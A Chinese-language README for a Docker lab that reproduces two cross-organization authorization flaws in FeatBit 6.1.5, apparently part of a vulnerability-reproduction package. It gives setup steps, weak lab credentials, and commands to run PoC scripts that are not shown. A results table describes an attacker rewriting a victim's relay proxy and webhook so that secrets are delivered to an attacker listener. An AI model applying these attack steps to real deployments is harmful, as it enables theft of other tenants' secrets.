# FeatBit 6.1.5 漏洞复现环境（repro 镜像）

面向拿到镜像 tar 的使用者：这是一套可直接启动的 FeatBit 6.1.5（受影响版本）api-server +
PostgreSQL 16 单容器实验环境，用于复现 CWE-639 跨组织授权缺陷：

- `CVE-2026-162659` —— 跨组织接管 Relay Proxy 并窃取环境密钥 / feature flag / segment（种子）
- `CVE-2026-162658` —— 跨组织接管 Webhook、劫持投递并读取投递记录（扩展候选，discovered_from 种子）

每条漏洞的结论、证据与边界见各自的 `REPORT-CVE-<id>.md`；本 README 只做导航与环境说明。

## 1. 镜像与外部 tar

- 镜像（导入后 `docker images` 中显示）：`featbit:6.1.5`，digest
  `sha256:0fa04cd7b59213181cadf1d6d744f9dd23e8de4f5acf9cbd356f3725621012d2`（与 `MANIFEST.json` 的
  `image.digest` 一致）。
- 外部 tar：**不在本交付目录内**，放在交付约定的外部 tar 目录（本机为工程同级的 `docker_tar/`，
  文件名 `featbit_6.1.5.tar`；可用 `ls ../docker_tar/*.tar` 或你收到的外部 tar 路径自发现）。
  - `tar_bytes` = 547227648；`tar_sha256` =
    `485bd623f88d144884eb04b469875d434077909a88bf098824f2d7cdc5dbf36a`（以 `MANIFEST.json` 的
    `image.tar_sha256` / `image.tar_bytes` 为准）。
- 导入与校验：

```bash
sha256sum <外部 tar 目录>/featbit_6.1.5.tar        # 应为上面的 tar_sha256
docker load -i <外部 tar 目录>/featbit_6.1.5.tar
docker images | grep featbit                       # -> featbit  6.1.5
docker image inspect featbit:6.1.5 --format '{{.Id}}'   # 应为上面的 digest
```

## 2. 启动

```bash
docker run -d --name featbit-repro -p 127.0.0.1:18090:5000 featbit:6.1.5
# 首次启动：初始化 PostgreSQL 数据目录 + 导入 FeatBit schema/种子，约 10~20 秒
# 就绪检查（轮询）：
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18090/health/liveness   # 200
curl -sS http://127.0.0.1:18090/health/readiness                                  # Healthy
```

- 端口：容器内 5000（api-server）与 5432（PostgreSQL，仅容器内 127.0.0.1，不对外）。
  上面的命令把 5000 映射到宿主 `127.0.0.1:18090`（只绑回环，勿暴露到公网）。
- 如果改用 `docker run -P`：每次重新运行端口都会重新分配，需用 `docker port featbit-repro` 现查。
- 容器内：entrypoint 以 `postgres` 用户初始化并启动 PostgreSQL（执行 `db-init/*.sql`，含 FeatBit
  官方 v0.0.0–v6.1.0 迁移脚本与实验室种子 `zz-victim-org.sql`），随后以非 root 用户 `app` 启动
  `dotnet /app/Api.dll`。无需 `--privileged`、`--cap-add`、`--device`、宿主网络或 docker.sock。
- 数据保存在容器可写层：`docker stop/start` 保留；删除容器后重新创建即回到初始种子状态。

## 3. 默认凭据（仅本机实验）

| 账号 | 口令 | 组织 | 角色 |
|---|---|---|---|
| `test@featbit.com` | `123456` | `playground` | 内置 Owner（实验中的「攻击者」） |
| `victim@featbit.com` | `123456` | `victim-org` | 内置 Owner（实验中的「受害方」，由实验室种子创建） |
| PostgreSQL | 用户 `postgres`，trust 认证 | — | 仅容器内 127.0.0.1:5432 |

- 登录：`POST http://127.0.0.1:18090/api/v1/identity/login-by-email`，
  body `{"email":"test@featbit.com","password":"123456"}` → `data.token`（JWT）。
- 之后的 API 请求需要带两个头：`Authorization: Bearer <token>`、`Workspace: <workspaceId>`、
  `Organization: <orgId>`。workspace / organization id 可用
  `GET /api/v1/user/workspaces`、`GET /api/v1/organizations`（带 `Workspace` 头）查得。
- 可用环境变量覆盖（`docker run -e`）：`Postgres__ConnectionString`、`Jwt__Key`、
  `Webhook__AllowedAddresses`（见 §6）。

## 4. 一键验证

```bash
curl -sS -o /dev/null -w 'liveness=%{http_code}\n' http://127.0.0.1:18090/health/liveness
curl -sS -X POST http://127.0.0.1:18090/api/v1/identity/login-by-email \
  -H 'Content-Type: application/json' \
  -d '{"email":"test@featbit.com","password":"123456"}'
# 预期：liveness=200；登录响应 {"success":true,"errors":[],"data":{"isSsoFirstLogin":false,"token":"eyJ..."}}
```

## 5. 漏洞复现（可重跑）

```bash
cd <本交付目录>
REPRO_NONCE=... bash <vul kit>/scripts/repro-verify.sh poc/cve-2026-162659.py \
    --target http://127.0.0.1:18090 --cve CVE-2026-162659 \
    --capture-filter "tcp port 18090 or tcp port 19162" --iface any --update-manifest
REPRO_NONCE=... bash <vul kit>/scripts/repro-verify.sh poc/cve-2026-162658.py \
    --target http://127.0.0.1:18090 --cve CVE-2026-162658 \
    --capture-filter "tcp port 18090 or tcp port 19162" --iface any --update-manifest

# 单独重跑 PoC（不抓包）
REPRO_NONCE=RV-... python3 poc/cve-2026-162659.py --target http://127.0.0.1:18090
REPRO_NONCE=RV-... python3 poc/cve-2026-162658.py --target http://127.0.0.1:18090
```

- 两个 PoC 都会在宿主 docker 网桥网关（自动探测 `docker0` 地址，默认 `172.17.0.1`）的 19162 端口
  起一个临时 HTTP 监听器，作为「攻击者服务器」接收 api-server 的外带流量（种子漏洞的
  `/api/public/proxy/bootstrap` 回连、候选漏洞的 webhook 投递）。可用 `--callback-host/--callback-port` 覆盖。
  `172.17.0.1` 是宿主 docker0 网桥地址（仅本机容器可达），停止 PoC 后监听器即关闭。
- PoC 依赖容器处于初始种子状态（两个组织、两个默认用户）即可，多次运行会各自新建带 nonce 后缀的
  项目/对象，互不干扰。

## 6. 镜像配置与已知现象

- 镜像内固定环境变量：`DbProvider=Postgres`、`MqProvider=Postgres`、`CacheProvider=None`、
  `Postgres__ConnectionString=Host=127.0.0.1;Port=5432;Username=postgres;Password=postgres;Database=featbit`、
  `Jwt__Algorithm=HS256`、`Jwt__Key=<实验值>`、`ENABLE_OPENTELEMETRY=false`。
- `Webhook__AllowedAddresses=172.17.0.0/16`（**仅实验室设置**）：FeatBit 6.1.5 的 webhook 发送器默认
  使用 AntiSSRF 策略（`ExternalOnlyLatest`，只允许公网地址），本镜像放行 docker 网桥段，让本机
  攻击者监听器（`172.17.0.1`）替代真实场景里的公网攻击者地址。它只影响 webhook 投递目标校验，
  与两个跨组织授权缺陷本身无关；真实部署里攻击者用公网 URL 即可。
- 已知现象：
  - 首次启动 10~20 秒内 `/health/liveness` 可能尚未就绪（DB 初始化中），轮询 `/health/readiness`
    返回 `Healthy` 再开始操作。
  - 应用日志是 Serilog 紧凑 JSON（`docker logs featbit-repro`），含 `X-Forwarded-For` 与请求日志，属正常。
  - 启动时 DataProtection 会打印「Storing keys in a directory … may not be persisted」warning，属正常。
  - `victim-org` 用户是实验室 SQL 种子建的第二个组织 Owner；通过 API 新建第二个组织需要
    `multi-organization` license（本镜像未含 license），故按种子预置。
  - 「attack relay proxy / webhook」类漏洞需要攻击者知道受害对象的 GUID（CVE 描述里的 "supplying
    their id"），PoC 中该 id 由受害方账号创建后提供。

## 7. 安全声明

- 默认口令很弱（`123456` / PostgreSQL trust），且镜像放行了 `172.17.0.0/16` 的 webhook 投递。
  **严禁把本环境暴露到公网或不可信网络**；请只绑定 `127.0.0.1`（如 §2 所示），实验后
  `docker rm -f featbit-repro`。
- 容器不需要特权、宿主网络、docker.sock 或额外 capabilities。

## 8. 瘦身审计摘要

- `slimming.profile` = `repro-rebuild`；`before_bytes` = 2309254504（同源码单阶段 SDK 基线构建，
  `Dockerfile.before`，仅用于量测）→ `after_bytes` = 539398749（最终镜像，实测
  `docker image inspect featbit:6.1.5 --format '{{.Size}}'`）。
- `methods`：multi-stage-build、drop-sdk-build-stage、prune-non-linux-runtimes、
  apt-no-install-recommends-same-layer-clean、drop-docs-man-locale。
- 细节见 `MANIFEST.json` 的 `image.slimming`；构建材料（Dockerfile / entrypoint / db-init / 源码
  打包上下文）已归档到工程同级的 `featbit_6.1.5_build/`（不随交付目录保留）。

## 9. 本环境不展示什么（边界）

- 只含 FeatBit **api-server** 与 PostgreSQL；不含 UI（front-end）与 evaluation-server（两个漏洞的
  利用链都在 api-server，补丁另有 evaluation-server 配套改动未覆盖）。
- 未启用 MongoDB provider 路径（补丁同时改了 MongoDB 与 EF Core 两套实现，本环境只验证 Postgres）。
- 未启用 `multi-organization` license：第二组织为 SQL 预置。
- 未测试 `DELETE /api/v1/relay-proxies/{id}` 跨组织删除（同缺陷，破坏性未执行）与
  `POST /api/v1/webhooks/send`（不按 id 取对象）。
- webhook 投递到私有地址依赖 §6 的实验室设置；默认 AntiSSRF 策略下只能投递到公网 URL。

## 10. 交付文件

| 文件 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（镜像 digest / tar 校验和 / 瘦身审计 / 每条 CVE 条目） |
| `README.md` | 本文件 |
| `REPORT-CVE-2026-162659.md` / `REPORT-CVE-2026-162658.md` | 两条漏洞的复现报告 |
| `poc/cve-2026-162659.py` / `poc/cve-2026-162658.py` | 单文件 PoC（标准库） |
| `evidence/CVE-2026-162659.pcap` / `evidence/CVE-2026-162658.pcap` | 真实抓包（sha256/帧数见 `evidence/SHA256SUMS`） |
| `evidence/SHA256SUMS` / `evidence/MAP.tsv` | 证据校验和与抓包元数据 |
| `docs/CVE-2026-162659-nvd-candidates.md` | 扩展候选检索记录与候选处理说明 |

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162659 | PASS | 259 | evidence/CVE-2026-162659.pcap | poc/cve-2026-162659.py | REPORT-CVE-2026-162659.md | attacker(org playground) PUT /relay-proxies/01a2cbdc-176c-7540-87d4-ceae1513b419 HTTP 200 -> victim list shows name pwned-rv-3a3bf19749fc847fe1331c4f; sync?host=http://172.17.0.1:19162 HTTP 200 delivered POST /api/public/proxy/bootstrap with Authorization=rp-Nzg0ODI... (victim rp key) and 3 victim env secret values + flag victim-flag-rv-3a3bf19749fc847fe1331c4f + segment victim-seg-rv-3a3bf19749fc847fe1331c4f; controls: own-org list empty, victim-org header 403, random id 404, unauth 401 |
| CVE-2026-162658 | PASS | 237 | evidence/CVE-2026-162658.pcap | poc/cve-2026-162658.py | REPORT-CVE-2026-162658.md | attacker(org playground) PUT /webhooks/01a2cbdd-4aa4-7f6c-96b7-ef03b0b2cdc9 HTTP 200 rewrote victim webhook to http://172.17.0.1:19162/attacker-hook-rv-31243003388afd916c599098 + attacker secret; victim flag victim-wh-flag-rv-31243003388afd916c599098 delivered to attacker listener (X-FeatBit-Signature-256=HMAC(attacker secret), payload has flag+org nonce RV-31243003388afd916c599098); attacker GET deliveries read payload; attacker DELETE removed victim webhook (victim list empty); controls: own-org list empty, victim-org header 403, random id empty, unauth 401 |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
